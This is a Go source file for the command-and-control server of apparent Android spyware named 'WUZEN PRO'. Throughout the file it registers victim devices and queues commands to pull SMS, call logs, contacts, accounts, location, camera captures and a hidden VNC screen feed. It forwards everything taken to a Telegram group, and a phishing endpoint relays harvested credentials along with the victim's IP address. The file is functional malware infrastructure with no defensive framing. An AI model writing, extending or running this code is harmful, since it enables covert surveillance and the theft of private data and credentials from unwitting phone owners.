package c2

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"strings"
	"time"

	"github.com/gin-contrib/sse"
	"github.com/gin-gonic/gin"
	"github.com/gorilla/websocket"
	"github.com/rs/zerolog/log"
	"wuzengo/pkg/models"
)

// LegacyPoll handles GET /call - agent long-poll for commands.
func (s *Server) handleLegacyPoll(c *gin.Context) {
	deviceID := c.Query("id")
	if deviceID == "" {
		c.JSON(http.StatusBadRequest, gin.H{"error": "missing id parameter"})
		return
	}

	// Check if device exists
	device, err := s.registry.GetDevice(c.Request.Context(), deviceID)
	if err != nil {
		c.JSON(http.StatusNotFound, gin.H{"error": "device not found"})
		return
	}

	// Update last seen
	device.LastSeen = time.Now().Unix()
	device.Status = "online"
	_ = s.registry.UpdateDevice(c.Request.Context(), device)

	// Check for WebSocket upgrade request
	if c.Request.Header.Get("Upgrade") == "websocket" {
		s.handleAgentCommandsWS(c)
		return
	}

	// Long-poll: wait for command (up to 30 seconds)
	ctx, cancel := context.WithTimeout(c.Request.Context(), 30*time.Second)
	defer cancel()

	// Poll for command
	ticker := time.NewTicker(1 * time.Second)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			// Timeout - return empty JSON object
			c.JSON(http.StatusOK, gin.H{})
			return
		case <-ticker.C:
			cmd, err := s.registry.GetPendingCommand(c.Request.Context(), deviceID)
			if err == nil && cmd != nil {
				// Mark as delivered
				_ = s.registry.MarkCommandDelivered(c.Request.Context(), cmd.ID)
				c.JSON(http.StatusOK, cmd)
				return
			}
		}
	}
}

// LegacyExfil handles POST /call - agent exfiltration (compat).
func (s *Server) handleLegacyExfil(c *gin.Context) {
	var exfil models.ExfilData
	if err := c.ShouldBindJSON(&exfil); err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": "invalid json"})
		return
	}

	// Validate required fields
	if exfil.DeviceID == "" || exfil.Type == "" {
		c.JSON(http.StatusBadRequest, gin.H{"error": "missing required fields"})
		return
	}

	exfil.Timestamp = time.Now().Unix()

	// Handle based on type
	switch exfil.Type {
	case models.ExfilRegister, models.ExfilRegNew:
		// Device registration
		s.handleAgentRegistration(c, &exfil)
	case models.ExfilText:
		// Text exfil (SMS, call logs, contacts, etc.)
		s.handleTextExfil(c, &exfil)
	case models.ExfilLocation:
		// Location exfil
		s.handleLocationExfil(c, &exfil)
	case models.ExfilCamera:
		// Camera exfil
		s.handleCameraExfil(c, &exfil)
	default:
		log.Warn().Str("type", string(exfil.Type)).Str("device_id", exfil.DeviceID).Msg("unknown exfil type")
	}

	c.JSON(http.StatusOK, gin.H{"success": true})
}

// LegacyDashboardCommand handles POST /send - dashboard sends command to agent (compat).
func (s *Server) handleLegacyDashboardCommand(c *gin.Context) {
	var req struct {
		ID      string `json:"id" binding:"required"`
		Message string `json:"message" binding:"required"`
	}

	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": "invalid json"})
		return
	}

	// Verify device exists
	_, err := s.registry.GetDevice(c.Request.Context(), req.ID)
	if err != nil {
		c.JSON(http.StatusNotFound, gin.H{"error": "device not found"})
		return
	}

	// Map message to command type
	cmdType := mapLegacyMessageToCommandType(req.Message)
	if cmdType == models.CmdUnknown {
		c.JSON(http.StatusBadRequest, gin.H{"error": "unknown command"})
		return
	}

	// Special handling for VNC
	if cmdType == models.CmdVNC || req.Message == "vnc" {
		// VNC command - device will connect to /vnc SSE or WebSocket
		cmd := &models.Command{
			ID:        "cmd-" + time.Now().Format("20060102150405.000000"),
			DeviceID:  req.ID,
			Type:      models.CmdVNC,
			CreatedAt: time.Now().Unix(),
			ExpiresAt: time.Now().Add(30 * time.Second).Unix(),
			Delivered: false,
		}
		if err := s.registry.CreateCommand(c.Request.Context(), cmd); err != nil {
			log.Error().Err(err).Msg("failed to create VNC command")
			c.JSON(http.StatusInternalServerError, gin.H{"error": "failed to queue command"})
			return
		}
		c.JSON(http.StatusOK, gin.H{"success": true})
		return
	}

	// Regular command
	cmd := &models.Command{
		ID:        "cmd-" + time.Now().Format("20060102150405.000000"),
		DeviceID:  req.ID,
		Type:      cmdType,
		CreatedAt: time.Now().Unix(),
		ExpiresAt: time.Now().Add(30 * time.Second).Unix(),
		Delivered: false,
	}
	if err := s.registry.CreateCommand(c.Request.Context(), cmd); err != nil {
		log.Error().Err(err).Msg("failed to create command")
		c.JSON(http.StatusInternalServerError, gin.H{"error": "failed to queue command"})
		return
	}

	c.JSON(http.StatusOK, gin.H{"success": true})
}

// LegacyVNCSSE handles GET /vnc - VNC Server-Sent Events (compat).
func (s *Server) handleLegacyVNCSSE(c *gin.Context) {
	deviceID := c.Query("id")
	if deviceID == "" {
		c.JSON(http.StatusBadRequest, gin.H{"error": "missing id parameter"})
		return
	}

	// Verify device exists
	_, err := s.registry.GetDevice(c.Request.Context(), deviceID)
	if err != nil {
		c.JSON(http.StatusNotFound, gin.H{"error": "device not found"})
		return
	}

	// Set SSE headers
	c.Writer.Header().Set("Content-Type", "text/event-stream")
	c.Writer.Header().Set("Cache-Control", "no-cache")
	c.Writer.Header().Set("Connection", "keep-alive")
	c.Writer.Header().Set("X-Accel-Buffering", "no")

	// Create SSE channel
	clientChan := make(chan sse.Event, 10)
	c.Stream(func(w io.Writer) bool {
		select {
		case <-c.Request.Context().Done():
			return false
		case event := <-clientChan:
			if err := sse.Encode(w, event); err != nil {
				return false
			}
			return true
		case <-time.After(200 * time.Millisecond):
			// Heartbeat
			if err := sse.Encode(w, sse.Event{Data: "heartbeat"}); err != nil {
				return false
			}
			return true
		}
	})
}

// LegacyVNCFrame handles POST /vnc - agent sends VNC frame (compat).
func (s *Server) handleLegacyVNCFrame(c *gin.Context) {
	var frame models.VNCFrame
	if err := c.ShouldBindJSON(&frame); err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": "invalid json"})
		return
	}

	if frame.DeviceID == "" || len(frame.Image) == 0 {
		c.JSON(http.StatusBadRequest, gin.H{"error": "missing required fields"})
		return
	}

	frame.Timestamp = time.Now().Unix()

	// Broadcast to dashboard viewers via hub
	s.hub.BroadcastVNC(&frame)

	c.JSON(http.StatusOK, gin.H{"success": true})
}

// AgentRegister handles GET /api/v1/agent/register - new protocol registration.
func (s *Server) handleAgentRegister(c *gin.Context) {
	var device models.Device
	if err := c.ShouldBindJSON(&device); err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": "invalid json"})
		return
	}

	if device.UUID == "" {
		c.JSON(http.StatusBadRequest, gin.H{"error": "missing device id"})
		return
	}

	device.Issued = time.Now().Unix()
	device.LastSeen = time.Now().Unix()
	device.Status = "online"

	if err := s.registry.CreateDevice(c.Request.Context(), &device); err != nil {
		// If device already exists, update it
		if strings.Contains(err.Error(), "already exists") {
			existing, _ := s.registry.GetDevice(c.Request.Context(), device.UUID)
			if existing != nil {
				device.ThreadID = existing.ThreadID
				_ = s.registry.UpdateDevice(c.Request.Context(), &device)
			}
		} else {
			log.Error().Err(err).Msg("failed to create device")
			c.JSON(http.StatusInternalServerError, gin.H{"error": "failed to register device"})
			return
		}
	}

	// Create Telegram forum topic for new device
	topicName := device.Brand + " " + device.Model + " (" + device.UUID[:8] + ")"
	threadID, err := s.bot.CreateForumTopic(topicName)
	if err != nil {
		log.Error().Err(err).Msg("failed to create forum topic")
	} else {
		device.ThreadID = threadID
		_ = s.registry.UpdateDevice(c.Request.Context(), &device)
	}

	c.JSON(http.StatusOK, gin.H{"success": true, "thread_id": device.ThreadID})
}

// AgentCommandsWS handles GET /api/v1/agent/commands - WebSocket upgrade for commands.
func (s *Server) handleAgentCommandsWS(c *gin.Context) {
	deviceID := c.Query("id")
	if deviceID == "" {
		c.JSON(http.StatusBadRequest, gin.H{"error": "missing id parameter"})
		return
	}

	// Verify device exists
	device, err := s.registry.GetDevice(c.Request.Context(), deviceID)
	if err != nil {
		c.JSON(http.StatusNotFound, gin.H{"error": "device not found"})
		return
	}

	// Upgrade to WebSocket
	upgrader := websocket.Upgrader{
		CheckOrigin: func(r *http.Request) bool { return true },
	}
	conn, err := upgrader.Upgrade(c.Writer, c.Request, nil)
	if err != nil {
		log.Error().Err(err).Msg("websocket upgrade failed")
		return
	}

	// Register in hub
	client := s.hub.Register(deviceID, conn)

	// Update device status
	device.Status = "online"
	device.LastSeen = time.Now().Unix()
	_ = s.registry.UpdateDevice(c.Request.Context(), device)

	// Send any pending commands immediately
	go func() {
		for {
			cmd, err := s.registry.GetPendingCommand(c.Request.Context(), deviceID)
			if err != nil {
				break // No more pending commands
			}
			_ = s.registry.MarkCommandDelivered(c.Request.Context(), cmd.ID)
			if err := s.hub.SendCommand(deviceID, cmd); err != nil {
				log.Error().Err(err).Str("device_id", deviceID).Msg("failed to send command via WS")
				break
			}
		}
	}()

	// Start read and write pumps
	ctx := c.Request.Context()
	go client.ReadPump(ctx)
	go client.WritePump(ctx)

	// Wait for connection to close
	<-ctx.Done()
}

// AgentExfil handles POST /api/v1/agent/exfil - new protocol exfiltration.
func (s *Server) handleAgentExfil(c *gin.Context) {
	var exfil models.ExfilData
	if err := c.ShouldBindJSON(&exfil); err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": "invalid json"})
		return
	}

	exfil.Timestamp = time.Now().Unix()

	// Forward to Telegram based on type
	switch exfil.Type {
	case models.ExfilText:
		s.handleTextExfil(c, &exfil)
	case models.ExfilLocation:
		s.handleLocationExfil(c, &exfil)
	case models.ExfilCamera:
		s.handleCameraExfil(c, &exfil)
	case models.ExfilRegister, models.ExfilRegNew:
		s.handleAgentRegistration(c, &exfil)
	}

	c.JSON(http.StatusOK, gin.H{"success": true})
}

// AgentVNCWS handles GET /api/v1/agent/vnc - WebSocket for VNC streaming.
func (s *Server) handleAgentVNCWS(c *gin.Context) {
	deviceID := c.Query("id")
	if deviceID == "" {
		c.JSON(http.StatusBadRequest, gin.H{"error": "missing id parameter"})
		return
	}

	// Verify device exists
	device, err := s.registry.GetDevice(c.Request.Context(), deviceID)
	if err != nil {
		c.JSON(http.StatusNotFound, gin.H{"error": "device not found"})
		return
	}

	// Upgrade to WebSocket
	upgrader := websocket.Upgrader{
		CheckOrigin: func(r *http.Request) bool { return true },
	}
	conn, err := upgrader.Upgrade(c.Writer, c.Request, nil)
	if err != nil {
		log.Error().Err(err).Msg("vnc websocket upgrade failed")
		return
	}

	// Register in hub
	client := s.hub.Register(deviceID, conn)

	// Update device status
	device.Status = "online"
	device.LastSeen = time.Now().Unix()
	_ = s.registry.UpdateDevice(c.Request.Context(), device)

	// Start read and write pumps for VNC
	ctx := c.Request.Context()
	go client.ReadPump(ctx)
	go client.WritePump(ctx)

	// Wait for connection to close
	<-ctx.Done()
}

// DashboardCommand handles POST /api/v1/dashboard/command - new dashboard command API.
func (s *Server) handleDashboardCommand(c *gin.Context) {
	var req struct {
		DeviceID string        `json:"device_id" binding:"required"`
		Type     models.CommandType `json:"type" binding:"required"`
		Payload  []byte        `json:"payload,omitempty"`
	}

	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": "invalid json"})
		return
	}

	// Verify device exists
	_, err := s.registry.GetDevice(c.Request.Context(), req.DeviceID)
	if err != nil {
		c.JSON(http.StatusNotFound, gin.H{"error": "device not found"})
		return
	}

	// Create command
	cmd := &models.Command{
		ID:        "cmd-" + time.Now().Format("20060102150405.000000"),
		DeviceID:  req.DeviceID,
		Type:      req.Type,
		Payload:   req.Payload,
		CreatedAt: time.Now().Unix(),
		ExpiresAt: time.Now().Add(30 * time.Second).Unix(),
		Delivered: false,
	}

	if err := s.registry.CreateCommand(c.Request.Context(), cmd); err != nil {
		log.Error().Err(err).Msg("failed to create command")
		c.JSON(http.StatusInternalServerError, gin.H{"error": "failed to queue command"})
		return
	}

	// Try to send via WebSocket if connected
	if err := s.hub.SendCommand(req.DeviceID, cmd); err != nil {
		// Command queued, agent will pick up on next poll
		log.Debug().Err(err).Str("device_id", req.DeviceID).Msg("command queued, no WS connection")
	}

	c.JSON(http.StatusOK, gin.H{"success": true, "command_id": cmd.ID})
}

// PhishExfil handles POST /api/v1/phish/exfil - phishing kit exfiltration.
func (s *Server) handlePhishExfil(c *gin.Context) {
	var exfil models.PhishExfil
	if err := c.ShouldBindJSON(&exfil); err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": "invalid json"})
		return
	}

	exfil.Timestamp = time.Now().Unix()
	exfil.IP = c.ClientIP()
	exfil.UserAgent = c.Request.UserAgent()

	// Store in database (phish:<timestamp>:<target>)
	// For now, just forward to Telegram
	message := "🎣 Phishing Exfil: " + exfil.Target + "\n"
	for k, v := range exfil.Fields {
		message += k + ": " + v + "\n"
	}
	message += "IP: " + exfil.IP + "\n"
	message += "UA: " + exfil.UserAgent

	_ = s.bot.SendToMainGroup(message)

	c.JSON(http.StatusOK, gin.H{"success": true})
}

// HealthCheck handles GET /healthz - liveness probe.
func (s *Server) handleHealth(c *gin.Context) {
	c.JSON(http.StatusOK, gin.H{"status": "ok"})
}

// handleDashboardIndex handles GET / - legacy dashboard.
func (s *Server) handleDashboardIndex(c *gin.Context) {
	devices, err := s.registry.ListDevices(c.Request.Context())
	if err != nil {
		log.Error().Err(err).Msg("failed to list devices")
		devices = []*models.Device{}
	}

	c.HTML(http.StatusOK, "dashboard.tmpl", gin.H{
		"devices": devices,
		"title":   "WUZEN PRO Dashboard",
	})
}

// --- Helper functions ---

func (s *Server) handleAgentRegistration(c *gin.Context, exfil *models.ExfilData) {
	var device models.Device
	if err := json.Unmarshal([]byte(exfil.Data), &device); err != nil {
		log.Error().Err(err).Msg("failed to unmarshal device registration")
		return
	}

	device.Issued = time.Now().Unix()
	device.LastSeen = time.Now().Unix()
	device.Status = "online"

	if err := s.registry.CreateDevice(c.Request.Context(), &device); err != nil {
		if strings.Contains(err.Error(), "already exists") {
			existing, _ := s.registry.GetDevice(c.Request.Context(), device.UUID)
			if existing != nil {
				device.ThreadID = existing.ThreadID
				_ = s.registry.UpdateDevice(c.Request.Context(), &device)
			}
		} else {
			log.Error().Err(err).Msg("failed to create device from registration")
		}
	}

	// Create Telegram forum topic
	topicName := device.Brand + " " + device.Model + " (" + device.UUID[:8] + ")"
	threadID, err := s.bot.CreateForumTopic(topicName)
	if err != nil {
		log.Error().Err(err).Msg("failed to create forum topic for registered device")
	} else {
		device.ThreadID = threadID
		_ = s.registry.UpdateDevice(c.Request.Context(), &device)
	}
}

func (s *Server) handleTextExfil(c *gin.Context, exfil *models.ExfilData) {
	// Forward to Telegram
	message := "📩 Exfil from " + exfil.DeviceID + " (type: " + string(exfil.Type) + ")\n" + exfil.Data
	_ = s.bot.SendToMainGroup(message)
}

func (s *Server) handleLocationExfil(c *gin.Context, exfil *models.ExfilData) {
	var loc struct {
		Lat float64 `json:"lat"`
		Lon float64 `json:"lon"`
		Alt float64 `json:"alt"`
	}
	if err := json.Unmarshal([]byte(exfil.Data), &loc); err != nil {
		log.Error().Err(err).Msg("failed to unmarshal location")
		return
	}

	exfil.Lat = loc.Lat
	exfil.Lon = loc.Lon
	exfil.Alt = loc.Alt

	_ = s.bot.SendLocation(s.bot.Config().MainChatID, loc.Lat, loc.Lon)
	_ = s.bot.SendToMainGroup("📍 Location from " + exfil.DeviceID + ": " + exfil.Data)
}

func (s *Server) handleCameraExfil(c *gin.Context, exfil *models.ExfilData) {
	// Decode base64 image and send to Telegram
	_ = s.bot.SendPhoto(s.bot.Config().MainChatID, []byte(exfil.Data))
	_ = s.bot.SendToMainGroup("📸 Camera capture from " + exfil.DeviceID)
}

func mapLegacyMessageToCommandType(message string) models.CommandType {
	message = strings.TrimSpace(message)
	switch message {
	case "call_log", "📃 Get Call Logs":
		return models.CmdCallLog
	case "all_sms", "📩 Get All Messages":
		return models.CmdAllSMS
	case "contacts", "👥 Get Contacts":
		return models.CmdContacts
	case "apps", "📱 Get All Apps":
		return models.CmdApps
	case "location", "📍 Get Location":
		return models.CmdLocation
	case "sim_info", "📶 Get SIM Info":
		return models.CmdSIMInfo
	case "front_camera", "📸 Front Camera":
		return models.CmdFrontCamera
	case "back_camera", "📸 Back Camera":
		return models.CmdBackCamera
	case "accounts", "👤 Get Account List":
		return models.CmdAccounts
	case "system_info", "🖥️ Get System Info":
		return models.CmdSystemInfo
	case "vnc", "💻 Hidden VNC":
		return models.CmdVNC
	default:
		return models.CmdUnknown
	}
}
